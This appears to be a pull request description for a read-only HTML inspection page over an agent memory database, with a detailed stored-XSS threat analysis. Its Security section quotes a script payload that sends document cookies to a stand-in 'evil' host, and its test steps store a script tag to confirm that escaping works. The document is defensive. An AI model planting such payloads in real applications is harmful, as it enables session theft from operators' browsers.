## Summary

Adds **R7-C3**: `GET /api/v1/inspect`, a read-only server-rendered HTML view of one profile's memory.

From the [`TencentDB-Agent-Memory`](https://github.com/TencentCloud/TencentDB-Agent-Memory) comparison — they ship MemoryPanel (React + Tailwind + Vite) for this. The diagnostic value is real; the build step isn't.

## Problem (with example)

The recurring question for any memory system is **"why did the agent recall that — or fail to?"** Today that means psql.

`/api/v1/stats` gives counts and bytes. It doesn't show the profile doc (injected into *every* system prompt), topic-track staleness, what was recently stored with what `fact_type`/`source`/`confidence`, or — the one that actually matters — **the supersede chain**.

`schema/10_records.sql` never deletes a reconciled fact: it flips `status` to `superseded` and points `superseded_by` at the replacement. So when someone reports "it forgot something it definitely knew", the fact is usually still there, superseded by a worse LLM rewrite. Finding it means writing the join by hand.

## Fix

One route, six bounded queries, one inline `<style>` block. No JS, no build step, no new dependency.

| Section | Why it's there |
|---|---|
| Profile doc (L3) | First thing to check when the agent is odd across *all* sessions |
| Topic tracks (L2) | `updated_at` exposes a stalled worker |
| Record counts | `superseded` climbing faster than `active` = reconciliation eating memory |
| Recent active facts (L1) | What's actually retrievable right now |
| **Supersede chain** | The "it forgot" answer |
| Consolidation checkpoint | How far behind the worker is |

Every query has a constant `LIMIT`, so page cost is corpus-independent.

## Security — please review this part

**Every value on this page is untrusted.** Facts and topic titles are model- or user-authored text; the API elsewhere labels this exact content `stored_untrusted`. A fact whose text is `<script>fetch('//evil/'+document.cookie)</script>` is a perfectly legal fact, and anyone who can get text into memory (the entire point of a memory system) would otherwise have stored XSS against the operator's browser.

Three defences, none sufficient alone:

1. **`_esc()` on every interpolated value** — no exceptions, not for enums or UUIDs. Those come from the DB, and the DB is what we're inspecting. Uses `quote=True` so a future edit moving a value into an attribute can't silently open a hole.
2. **`Content-Security-Policy: default-src 'none'`** — a miss in (1) still can't load or exfiltrate. `style-src 'unsafe-inline'` is for the one `<style>` block; no `script-src` allowance at all.
3. **No JS in the page**, so there's nothing legitimate for injected script to hide among.

Plus `nosniff` and `Cache-Control: no-store`.

`TestEscaping` asserts payloads are **escaped, not dropped** — an operator debugging a poisoned memory needs to see what it says. **Adding a field to the page means adding an escaping test in the same commit.**

Auth is the standard Bearer flow and every query runs inside `db_transaction(profile_id)`, so RLS scopes it. This endpoint has no privileged access.

### Browser access — deliberately not `?key=`

A query parameter would put the API key in browser history, the referrer header and every access log. Instead:

```bash
curl -sS -H "Authorization: Bearer $SAGE_API_KEY" \
    http://127.0.0.1:8744/api/v1/inspect > /tmp/sage.html && xdg-open /tmp/sage.html
```

or an nginx location that injects the header and is `allow 127.0.0.1; deny all;` (snippet in the plan doc).

## Files changed

| File | Change |
|---|---|
| `src/sage_mcp_server.py` | `GET /api/v1/inspect`; pure `_esc` / `_preview` / `_table` / `_render_inspect`; CSP + style constants |
| `tests/test_inspect_page.py` | **New** — 25 pure tests (6 escaping) + 3 integration |
| `docs/napmem/pr-r7-c3-inspect-page.md` | **New** — plan, security rationale, verification |

## Verification status

**Verified against a live PostgreSQL** (pgvector/pgvector:pg16, schema via `deploy_schema.sh`):

```
full suite, live DB:  171 passed, 0 failed, 0 skipped
main baseline:        143 passed
```

That includes `test_stored_xss_fact_is_escaped_end_to_end`, which stores a real `<script>` payload through the API and asserts the rendered page escapes it — the security claim is now demonstrated end to end, not just at the unit level.

> **Requires [#57](https://github.com/3s10/sage-postgres/pull/57).** The inspector reads `profiles`, which trips a pre-existing incomplete column grant. Without it this branch shows **2 integration failures**. **Merge #57 first.**

## How to verify (junior dev)

```powershell
git checkout feat/memory-inspect-page
$env:PYTHONPATH = "src"
python -m pytest tests/test_inspect_page.py -v   # 25 passed, 3 skipped
python -m pytest tests -q                        # 143 passed, 28 skipped
```

With a live database (after #57) — see [#57](https://github.com/3s10/sage-postgres/pull/57) for the container recipe:

```bash
python -m pytest tests -q                        # 171 passed
```

Prove the XSS defence by hand:

```bash
curl -sS -X POST .../api/v1/memory/store -d '{"text":"<script>alert(1)</script>", ...}'
curl -sS -H "Authorization: Bearer $KEY" .../api/v1/inspect | grep -c '&lt;script&gt;'  # >= 1
curl -sS -H "Authorization: Bearer $KEY" .../api/v1/inspect | grep -c '<script>'        # 0
```

## Definition of done

- [ ] Returns HTML for an authenticated profile; 401 without
- [ ] CSP `default-src 'none'`, `nosniff`, `no-store` all present
- [ ] Stored `<script>` renders escaped **and stays visible** as text
- [ ] Attribute-breakout payloads neutralised
- [ ] No `<script>`, `javascript:` or `on*` handlers in the page
- [ ] Brand-new empty profile renders without error
- [ ] Another profile's key shows none of this profile's rows

## Risk / rollback

Additive only — one new route, no schema change, no migration, no existing endpoint touched. `git revert` removes it cleanly.

## Merge order

**After [#57](https://github.com/3s10/sage-postgres/pull/57)** (hard dependency — 2 integration failures without it). Otherwise independent of #49 and #50 — different region of the file, no shared functions.

## Related docs

- [`docs/napmem/pr-r7-c3-inspect-page.md`](docs/napmem/pr-r7-c3-inspect-page.md)
- [`reviews/tencent_agent_memory_comparison.md`](reviews/tencent_agent_memory_comparison.md) (PR #54)
